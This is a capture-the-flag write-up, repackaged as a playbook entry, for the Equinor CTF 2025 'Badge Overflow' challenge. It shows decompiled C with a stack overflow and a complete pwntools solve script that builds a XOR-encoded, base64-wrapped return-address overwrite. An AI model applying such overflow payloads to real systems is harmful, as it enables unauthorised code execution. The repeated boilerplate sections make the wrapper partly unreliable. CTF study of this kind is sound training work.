# badge overflow: Why I Stopped Using Cyclic Patterns

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B289A9FA85A00A38`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/pwn/Badge Overflow/FesseMisk/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/pwn/Badge%20Overflow/FesseMisk/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

Standard buffer overflow with some reversible transforms: Decomp from binaryninja: Read input → base64 decode → XOR decrypt → overflow.

## Concept

Standard buffer overflow with some reversible transforms: Decomp from binaryninja: Read input → base64 decode → XOR decrypt → overflow.

## Objective

Reproduce the documented solution for badge overflow: Why I Stopped Using Cyclic Patterns and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Challenge
- Solve script

## Tools

python, pwntools, gdb

## Phases

### analysis: The Challenge

Standard buffer overflow with some reversible transforms: Decomp from binaryninja: Read input → base64 decode → XOR decrypt → overflow.

```c
void* xor_decrypt(int64_t arg1, int64_t arg2) {
    for (void* i = nullptr; i < arg2; i += 1)
        *(i + arg1) ^= *(i % 0xa + "I <3 klarz")
    return i
}

int32_t main() {
    int64_t dest;
    __builtin_memset(&dest, 0, 0x28);
    int64_t buf;
    __builtin_memset(&buf, 0, 0x64);
    
    fgets(&buf, 0x64, stdin);
    xor_decrypt(&dest, base64_decode(&buf, &dest));
    printf("%.40s\n", &dest);
}
```

### exploitation: Solve script

Simple. Pad to 0x38, append return address, XOR encrypt, base64 encode. Copy the base64 output, send it to my phone, flash the badge with NFC Tools and run to the flag decryptor to secure the first blood. Full disclosure: I had an LLM write the final script because I'm lazy and first blood doesn't care about your methods. I'm guessing the only reason I got first blood was the physical NFC badge requirement. Otherwise some team's AI agent would've probably beaten me 👀.

```python
#!/usr/bin/env python3
from pwn import *
import base64

context.arch = 'amd64'

def xor_encrypt(data, key=b"I <3 klarz"):
    result = bytearray()
    for i, byte in enumerate(data):
        result.append(byte ^ key[i % len(key)])
    return bytes(result)

payload = b"A" * 0x38 + p64(0x4011d6)
xor_payload = xor_encrypt(payload)
final = base64.b64encode(xor_payload)

print(final.decode())
```

**Expected:** return address, XOR encrypt, base64 encode.

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/pwn/Badge Overflow/FesseMisk/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/pwn/Badge%20Overflow/FesseMisk/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
